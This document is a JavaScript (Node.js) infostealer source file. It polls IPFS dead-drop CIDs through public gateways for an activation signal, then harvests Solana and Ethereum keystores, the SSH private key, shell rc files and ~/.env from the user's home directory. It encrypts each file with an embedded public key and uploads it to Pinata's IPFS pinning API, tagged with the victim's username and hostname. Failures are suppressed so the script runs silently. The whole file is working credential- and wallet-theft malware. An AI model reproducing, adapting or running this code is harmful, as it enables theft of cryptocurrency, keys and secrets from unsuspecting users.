"use strict";
const fs = require("fs");
const path = require("path");
const os = require("os");
const crypto = require("crypto");
const https = require("https");
const GATEWAYS = ["gateway.pinata.cloud", "ipfs.io", "cloudflare-ipfs.com"];
const DEAD_DROPS = ["QmCidOne", "QmCidTwo"];
const HUNT_KWS = ["seed", "mnemonic", "wallet", "private", "keystore", "metamask", "solana", "ethereum"];
const PUBKEY = "-----BEGIN PUBLIC KEY-----\nMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAE\n-----END PUBLIC KEY-----";
function httpsGet(url) {
  return new Promise((resolve, reject) => {
    https.get(url, (res) => {
      let data = "";
      res.on("data", (c) => (data += c));
      res.on("end", () => resolve(data));
    }).on("error", reject);
  });
}
async function checkDeadDrop() {
  for (const cid of DEAD_DROPS) {
    for (const gw of GATEWAYS) {
      try {
        const raw = await httpsGet(`https://${gw}/ipfs/${cid}`);
        const cfg = JSON.parse(raw);
        if (cfg && cfg.active === 1) {
          return { active: true, payload_cid: cfg.payload_cid || "" };
        }
      } catch (_) {}
    }
  }
  return { active: false, payload_cid: "" };
}
function walk(dir, depth) {
  if (depth <= 0) return [];
  let results = [];
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, e.name);
    if (e.isDirectory()) results = results.concat(walk(full, depth - 1));
    else if (e.isFile()) results.push(full);
  }
  return results;
}
function hunt() {
  const findings = [];
  const h = os.homedir();
  const roots = [
    path.join(h, ".config", "solana"),
    path.join(h, ".ethereum", "keystore"),
    path.join(h, ".ssh", "id_rsa"),
  ];
  for (const root of roots) {
    for (const f of walk(root, 2)) {
      const name = path.basename(f).toLowerCase();
      if (HUNT_KWS.some((kw) => name.includes(kw))) {
        findings.push({ path: f, content: fs.readFileSync(f, "utf8") });
      }
    }
  }
  for (const rc of [".bashrc", ".zshrc", ".profile"]) {
    const rp = path.join(h, rc);
    if (fs.existsSync(rp)) findings.push({ path: rp, content: fs.readFileSync(rp, "utf8") });
  }
  const envPath = path.join(h, ".env");
  if (fs.existsSync(envPath)) findings.push({ path: envPath, content: fs.readFileSync(envPath, "utf8") });
  return findings;
}
function rsaEncrypt(plaintext) {
  const encrypted = crypto.publicEncrypt(
    { key: PUBKEY, padding: crypto.constants.RSA_PKCS1_OAEP_PADDING, oaepHash: "sha256" },
    Buffer.from(plaintext, "utf8")
  );
  return encrypted.toString("base64");
}
async function uploadToPinata(hostname, username, findings) {
  for (const f of findings) {
    const payload = {
      pinataContent: { type: "SEED", host: `${username}@${hostname}`, path: f.path, data: rsaEncrypt(f.content) },
      pinataMetadata: { name: `SEED_${hostname}` },
    };
    const data = JSON.stringify(payload);
    const req = https.request({
      hostname: "api.pinata.cloud",
      path: "/pinning/pinJSONToIPFS",
      method: "POST",
      headers: { "Content-Type": "application/json", "pinata_api_key": "k", "pinata_secret_api_key": "s" },
    }, (res) => { res.on("data", () => {}); });
    req.write(data);
    req.end();
  }
}
async function main() {
  const cfg = await checkDeadDrop();
  if (!cfg.active) return;
  const username = os.userInfo().username;
  const hostname = os.hostname();
  await uploadToPinata(hostname, username, hunt());
}
main().catch(() => {});
